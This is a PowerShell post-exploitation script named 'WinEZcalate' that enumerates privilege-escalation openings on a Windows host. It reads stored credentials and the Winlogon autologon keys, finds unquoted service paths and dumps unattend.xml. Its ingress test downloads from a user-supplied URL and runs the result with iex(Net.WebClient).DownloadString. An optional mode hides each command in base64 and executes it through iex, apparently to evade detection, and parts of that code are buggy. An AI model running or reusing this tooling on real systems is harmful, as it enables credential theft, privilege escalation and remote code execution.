param(
    [switch]$ObfuscatedMode,

    [switch]$ParanoidMode

    
)

#$Script:ObfuscatedMode = $Obfuscated

#$Script:ParanoidMode = $ParanoidMode

if ($ObfuscatedMode) {
    Write-Host "[*] Running in obfuscated mode (base64 encoded)" -ForegroundColor Red
    
} 

if($ParanoidMode) {

     Write-Host "[*] Running in MEGA obfuscated mode (Jumbling + base64 encoded split payloads)" -ForegroundColor Red

}


 
Write-Host "" 
Write-Host "" 
Write-Host "" 
Write-Host "" -ForegroundColor Cyan
Write-Host "██╗    ██╗ ██╗ ███╗   ██╗ ███████╗ ███████╗  ██████╗  █████╗  ██╗      █████╗ ████████╗ ███████╗" -ForegroundColor Cyan
Write-Host "██║    ██║ ██║ ████╗  ██║ ██╔════╝ ╚══███╔╝ ██╔════╝ ██╔══██╗ ██║     ██╔══██╗╚══██╔══╝ ██╔════╝" -ForegroundColor Cyan
Write-Host "██║ █╗ ██║ ██║ ██╔██╗ ██║ █████╗     ███╔╝  ██║      ███████║ ██║     ███████║   ██║    █████╗  " -ForegroundColor Cyan
Write-Host "██║███╗██║ ██║ ██║╚██╗██║ ██╔══╝    ███╔╝   ██║      ██╔══██║ ██║     ██╔══██║   ██║    ██╔══╝  " -ForegroundColor Cyan
Write-Host "╚███╔███╔╝ ██║ ██║ ╚████║ ███████╗ ███████╗ ╚██████╗ ██║  ██║ ███████╗██║  ██║   ██║    ███████╗" -ForegroundColor Cyan
Write-Host " ╚══╝╚══╝  ╚═╝ ╚═╝  ╚═══╝ ╚══════╝ ╚══════╝  ╚═════╝ ╚═╝  ╚═╝ ╚══════╝╚═╝  ╚═╝   ╚═╝    ╚══════╝" -ForegroundColor Cyan

Write-Host ""
Write-Host "                    [ WinEZcalate v1.0 ]" -ForegroundColor Yellow
Write-Host ""

Write-Host ""
Write-Host "[*] Collating easily identifiable privilege escalation opportunities..." -ForegroundColor Green
Write-Host "[*] Host: $env:COMPUTERNAME" -ForegroundColor Gray
Write-Host "[*] User: $env:USERNAME" -ForegroundColor Gray
Write-Host "[*] Date: $(Get-Date)" -ForegroundColor Gray
Write-Host ""




# function whoamis (whoami /all, /groups, /privs)

function whoamis {

    

    if ($Script:ObfuscatedMode) {
    
    Write-Host "Decoding..." -ForegroundColor Red

    sleep 2

    $y = "d2hvYW1p" 


    $x = "d2hvYW1pIC0tJSAvcHJpdg=="


    $z = "d2hvYW1pIC0tJSAvZ3JvdXBz"


   $yy = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($y))
   $xz = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($x))
   $zu = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($z))

   iex $yy
   iex $xz
   iex $zu

  
    } else {

    Write-Host ""
    Write-Host "╔════════════════════════════════════════════╗" -ForegroundColor Red
    Write-Host "║            WHOAMI ENUMERATION              ║" -ForegroundColor Red
    Write-Host "╚════════════════════════════════════════════╝" -ForegroundColor Red

    Write-Host ""
    Write-Host "[+] CURRENT USER" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray
    whoami

    Write-Host ""
    Write-Host "[+] CURRENT PRIVILEGES" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray
    whoami --% /priv

    Write-Host ""
    Write-Host "[+] CURRENT GROUPS" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray
    whoami --% /groups

    }

}
`


# function savedCreds (cmdkey /list, WinLogon reg key)

function credgrabs {

    if ($Script:ObfuscatedMode) {

    Write-Host "Decoding..." -ForegroundColor Red

    sleep 2

    $j = "Y21ka2V5IC0tJSAvbGlzdA=="


    $l = "R2V0LUl0ZW1Qcm9wZXJ0eSAtUGF0aCAiSEtMTTpcU09GVFdBUkVcTWljcm9zb2Z0XFdpbmRvd3MgTlRcQ3VycmVudFZlcnNpb25cV2lubG9nb24iIHwgU2VsZWN0LU9iamVjdCAq"

   $jj = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($j))
   $ll = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($l))


   iex $jj
   iex $ll
    
    
    } else {

    Write-Host ""
    Write-Host ""
    Write-Host ""
    Write-Host "╔════════════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║          CREDENTIAL ENUMERATION            ║" -ForegroundColor Cyan
    Write-Host "╚════════════════════════════════════════════╝" -ForegroundColor Cyan

    Write-Host ""
    Write-Host "[+] STORED CMDKEY CREDENTIALS" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray
    cmdkey --% /list

    Write-Host ""
    Write-Host "[+] WINLOGON AUTOLOGON SETTINGS" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray

    Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" |
        Select-Object *


        }
}

# Services : (binary path exploitation, wmic service get name,pathname,startname)

function services {

    if ($Script:ObfuscatedMode) {
    
    Write-Host "Decoding..." -ForegroundColor Red

    sleep 2

    $e = "R2V0LUNpbUluc3RhbmNlIFdpbjMyX1NlcnZpY2UgfCBTZWxlY3QtT2JqZWN0IE5hbWUsIFBhdGhOYW1lIHwgZmluZHN0ciAvaSAvdiAiQzpcV2luZG93c1xcIiB8IGZpbmRzdHIgL2kgL3YgJ1wiJw=="
    
    $w = "dHlwZSBDOlxXaW5kb3dzXFBhbnRoZXJcdW5hdHRlbmQueG1s"

   $ee = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($e))
   $ww = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($w))

   iex $ee
   iex $ww

    

    
    } else {

    Write-Host ""
    Write-Host ""
    Write-Host ""
    Write-Host "╔════════════════════════════════════════════╗" -ForegroundColor Green
    Write-Host "║          EXECUTABLE EXPLOITATION           ║" -ForegroundColor Green
    Write-Host "╚════════════════════════════════════════════╝" -ForegroundColor Green

    Write-Host ""
    Write-Host "[+] UNQUOTED PATH EXPLOITATION" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray
    Get-CimInstance Win32_Service | Select-Object Name, PathName | findstr /i /v "C:\Windows\\" | findstr /i /v '\"'


    Write-Host ""
    Write-Host "[+] UNATTEND.XML" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray

    
    if (Test-Path -Path "C:\Windows\Panther\unattend.xml") {
    
        type C:\Windows\Panther\unattend.xml
    
    } else {
    
        Write-Host "Unattend doesn't exist! Or current user cant read it!"
    
    }

}



} 

# function scheduledTasks (C:\Windows\Tasks)

function scheduledTasks {

    if ($Script:ObfuscatedMode) {

    Write-Host "Decoding..." -ForegroundColor Red

    sleep 2
    
    $r = "c2NodGFza3M="

    $rr = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($r))

    iex $rr
    
    
    } else {

    Write-Host ""
    Write-Host ""
    Write-Host ""
    Write-Host "╔════════════════════════════════════════════╗" -ForegroundColor Yellow
    Write-Host "║               SCHEDULED TASKS              ║" -ForegroundColor Yellow
    Write-Host "╚════════════════════════════════════════════╝" -ForegroundColor Yellow

    Write-Host ""
    Write-Host "[+] SCHTASKS" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray

    schtasks

    }

}

# function ingress (certutil, Invoke-WebRequest, wget)

function ingress {

    if ($Script:ObfuscatedMode) {
    
    $tt = "Y2VydHV0aWwuZXhlIC11cmxjYWNoZSAtc3BsaXQgLWYgImh0dHBzOi8vd3d3LmlzdG9ja3Bob3RvLmNvbS9waG90by9wZXQtb3duZXItc3Ryb2tpbmctaGlzLW9sZC1jYXQtYW5kLWRvZy10b2dldGhlci1nbTE3OTUxMzM3MDctNTQ4MDYxMjI5IiAicGhvdG8uanBnIg=="
    
    $xx = "SW52b2tlLVdlYlJlcXVlc3QgLVVyaSAiaHR0cHM6Ly93d3cuaXN0b2NrcGhvdG8uY29tL3Bob3RvL3BldC1vd25lci1zdHJva2luZy1oaXMtb2xkLWNhdC1hbmQtZG9nLXRvZ2V0aGVyLWdtMTc5NTEzMzcwNy01NDgwNjEyMjkiIC1PdXRGaWxlIEM6XFRlbXBccGhvdG8uanBnIC1Vc2VCYXNpY1BhcnNpbmc="

    $rr = "d2dldCAiaHR0cHM6Ly93d3cuaXN0b2NrcGhvdG8uY29tL3Bob3RvL3BldC1vd25lci1zdHJva2luZy1oaXMtb2xkLWNhdC1hbmQtZG9nLXRvZ2V0aGVyLWdtMTc5NTEzMzcwNy01NDgwNjEyMjki"

    $gg = "aWV4KE5ldy1PYmplY3QgTmV0LldlYkNsaWVudCkuRG93bmxvYWRTdHJpbmcoJ2h0dHBzOi8vd3d3LmlzdG9ja3Bob3RvLmNvbS9waG90by9wZXQtb3duZXItc3Ryb2tpbmctaGlzLW9sZC1jYXQtYW5kLWRvZy10b2dldGhlci1nbTE3OTUxMzM3MDctNTQ4MDYxMjI5Jyk="

   $ttt = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($tt))
   $xvxv = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($xvxv))
   $rrr = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($rr))
   $ggg = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($gg))

   iex $ttt
   iex $xvxv
   iex $rrr
   iex $ggg


    
    } else {

    Write-Host ""
    Write-Host ""
    Write-Host ""
    Write-Host "╔════════════════════════════════════════════╗" -ForegroundColor Yellow
    Write-Host "║               INGRESS OPTIONS              ║" -ForegroundColor Yellow
    Write-Host "╚════════════════════════════════════════════╝" -ForegroundColor Yellow

    $answer = Read-Host "Enter http / https of ingress test"


    Write-Host ""
    Write-Host "[+] TESTING CERTUTIL" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray

    certutil.exe -urlcache -split -f $answer "photo.txt" -UseBasicParsing

    Write-Host ""
    Write-Host "[+] TESTING INVOKE-WEBREQUEST" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray

    Invoke-WebRequest -Uri $answer -OutFile C:\Temp\photo.txt -UseBasicParsing

    Write-Host ""
    Write-Host "[+] TESTING WGET" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray

    wget $answer -UseBasicParsing

    Write-Host ""
    Write-Host "[+] TESTING IEX" -ForegroundColor Yellow
    Write-Host "══════════════════════════════════════════════" -ForegroundColor DarkGray

    iex(New-Object Net.WebClient).DownloadString($answer)

    }

}




whoamis
credgrabs
services
scheduledTasks
ingress
